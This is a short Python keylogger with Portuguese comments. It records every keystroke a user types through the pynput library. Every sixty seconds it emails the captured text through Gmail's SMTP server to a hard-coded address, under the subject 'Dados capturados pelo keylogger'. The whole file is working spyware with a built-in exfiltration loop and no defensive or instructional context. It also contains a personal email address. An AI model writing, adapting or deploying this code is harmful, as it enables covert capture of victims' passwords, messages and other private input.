from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAÇÃO DO EMAIL PRA ENVIAR OS DADOS
EMAIL_ORIGEM = "icarocaina.dev@gmail.com"
EMAIL_DESTINO = "icarocaina.dev@gmail.com"
SENHA_EMAIL = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    # Agendar um timer de envio de email dos logs do keylogger
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass  # Ignorar as teclas Control, Shift, etc..

# Inicia o keylogger e o envio automático pro email
if __name__ == "__main__":
    enviar_email()
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()